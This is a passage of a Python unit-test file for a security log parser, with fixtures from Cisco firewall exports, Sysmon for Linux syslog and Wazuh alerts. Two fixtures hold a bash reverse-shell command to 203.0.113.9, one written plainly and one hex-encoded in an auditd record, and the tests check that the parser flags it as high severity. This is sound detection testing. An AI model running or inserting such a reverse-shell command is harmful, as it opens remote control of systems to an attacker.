                self.assertEqual("2026-10-03T17:58:25", n["ts"])

    def test_a_firewall_export_of_cisco(self):
        line = '"2026-10-03 17:58:25","[1,2]","Ann Smith (ann@example.com)","AD Users","C2S FTD","6","","10.0.0.5","51498","10.0.1.9","22","","1","ALLOW","","","2026-10-03 17:58:25","","1","1","60","40"'
        rows, summary = X._read_piece("c", "r", "\n".join([line] * 4), lambda *a, **k: None, use_model=False)
        n = rows[0]["n"]
        self.assertEqual(("secure-access-firewall-csv", "10.0.0.5", "10.0.1.9", "22"), (summary["format"], n["src_ip"], n["dst_ip"], n["dst_port"]))


class SysmonForLinuxThroughSyslog(unittest.TestCase):
    """/var/log/syslog of a machine with Sysmon for Linux: the start of a syslog line, then the event as XML."""

    def test_the_event_is_read_and_the_other_lines_stay(self):
        event = ('2026-10-22T13:30:02.752607+00:00 web1 sysmon: <Event><System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/><EventID>1</EventID>'
                 '<TimeCreated SystemTime="2026-10-22T13:30:02.752496000Z"/><Channel>Linux-Sysmon/Operational</Channel><Computer>web1</Computer></System><EventData>'
                 '<Data Name="Image">/usr/bin/bash</Data><Data Name="CommandLine">bash -i &gt;&amp; /dev/tcp/203.0.113.9/443 0&gt;&amp;1</Data><Data Name="User">www-data</Data>'
                 '<Data Name="ParentImage">/usr/sbin/apache2</Data></EventData></Event>')
        text = "\n".join([event, "2026-10-22T13:30:03.000000+00:00 web1 CRON[77]: (root) CMD (run-parts /etc/cron.hourly)", event])
        rows, summary = X._read_piece("c", "syslog", text, lambda *a, **k: None, use_model=False)
        seen = [r["n"] for r in rows if r["n"].get("cmdline")]
        self.assertEqual(2, len(seen))
        self.assertEqual(("bash -i >& /dev/tcp/203.0.113.9/443 0>&1", "www-data", "web1"), tuple(seen[0].get(k) for k in ("cmdline", "user", "host")))
        self.assertIn(seen[0].get("severity"), ("high", "critical"))
        self.assertTrue(any("CRON" in str(r["raw"]) for r in rows))


class WazuhExports(unittest.TestCase):
    """alerts.json of Wazuh: each line goes to the reader of its own log, with the agent as the machine."""

    @staticmethod
    def _alert(name="web1", agent="004", **k):
        return {"timestamp": "2026-12-20T10:00:00.000+0000", "rule": {"level": 3, "description": "A line", "id": "80700", "groups": ["local"]},
                "agent": {"id": agent, "name": name, "ip": "10.0.0.8"}, "manager": {"name": "siem1"}, "id": "1.1",
                "decoder": {"name": "x"}, "location": "/var/log/x", **k}

    def _read(self, alerts):
        rows, _ = X._read_piece("c", "alerts.json", "\n".join(map(json.dumps, alerts)), lambda *a, **k: None, use_model=False)
        return rows

    def test_audit_records_become_a_started_program(self):
        said = ('type=SYSCALL msg=audit(1797760800.100:77): arch=c000003e syscall=59 success=yes exit=0 ppid=700 pid=701 auid=4294967295 uid=33 gid=33 euid=33 tty=(none) '
                'comm="bash" exe="/usr/bin/bash" key="run" type=EXECVE msg=audit(1797760800.100:77): argc=3 a0="bash" a1="-c" a2=62617368202D69203E26202F6465762F7463702F3230332E302E3131332E392F34343320303E2631')
        rows = self._read([self._alert(full_log=said, decoder={"name": "auditd"}, data={"audit": {"exe": "/usr/bin/bash"}})] * 2)
        ran = [r["n"] for r in rows if "/dev/tcp/203.0.113.9/443" in str(r["n"].get("cmdline"))]
        self.assertTrue(ran)
        self.assertEqual("web1", ran[0]["host"])
        self.assertIn(ran[0].get("severity"), ("high", "critical"))

    def test_a_line_of_the_manager_names_its_own_machine(self):
        line = "Dec 20 10:00:00 db7 sshd[9]: Failed password for root from 203.0.113.9 port 4022 ssh2"
        rows = self._read([self._alert("siem1", "000", full_log=line, predecoder={"hostname": "db7", "program_name": "sshd"}, data={"srcip": "203.0.113.9", "dstuser": "root"})] * 3)
        self.assertEqual({("db7", "root", "203.0.113.9")}, {tuple(r["n"].get(k) for k in ("host", "user", "src_ip")) for r in rows})

    def test_a_cloud_event_keeps_its_own_names(self):
        event = {"eventTime": "2026-12-20T10:00:00Z", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging", "awsRegion": "eu-west-1",
                 "sourceIPAddress": "203.0.113.9", "userIdentity": {"type": "IAMUser", "userName": "ann", "arn": "arn:aws:iam::111122223333:user/ann"}}
        rows = self._read([self._alert("siem1", "000", location="Wazuh-AWS", decoder={"name": "json"}, data={"aws": event, "integration": "aws"})] * 2)
        self.assertIn(rows[0]["n"].get("severity"), ("medium", "high", "critical"))
        self.assertEqual("StopLogging", rows[0]["raw"].get("eventName"))

    def test_the_file_monitor_and_the_older_windows_line(self):
        rows = self._read([self._alert(decoder={"name": "syscheck_new_entry"}, syscheck={"path": "/etc/cron.d/x1", "event": "added", "mode": "realtime"}),
                           self._alert("PC1", full_log="2026 Dec 20 10:00:00 WinEvtLog: Security: AUDIT_FAILURE(4625): Microsoft-Windows-Security-Auditing: (no user): no domain: PC1.example.com: An account failed to log on.")])
        self.assertEqual(("file created", "/etc/cron.d/x1"), tuple(rows[0]["raw"].get(k) for k in ("event_type", "file_path")))
        self.assertEqual(("4625", "Security"), tuple(str(rows[1]["raw"].get(k)) for k in ("EventCode", "LogName")))

    def test_a_check_of_the_settings_is_no_attack(self):
        check = {"sca": {"type": "check", "policy": "CIS", "check": {"id": "1", "title": "Ensure an SSH setting is off", "result": "failed"}}}
        alert = self._alert(decoder={"name": "sca"}, location="sca", data=check)
        alert["rule"]["level"] = 9
        self.assertNotIn(self._read([alert] * 2)[0]["n"].get("severity"), ("medium", "high", "critical"))

    def test_other_products_with_an_agent_stay_as_they_are(self):
        row = {"@timestamp": "2026-12-20T10:00:00Z", "agent": {"name": "sensor1", "id": "9"}, "rule": {"id": "5", "name": "allow"}, "message": "session opened"}
        self.assertEqual("sensor1", self._read([row] * 2)[0]["raw"].get("agent.name"))


if __name__ == "__main__":
    unittest.main()
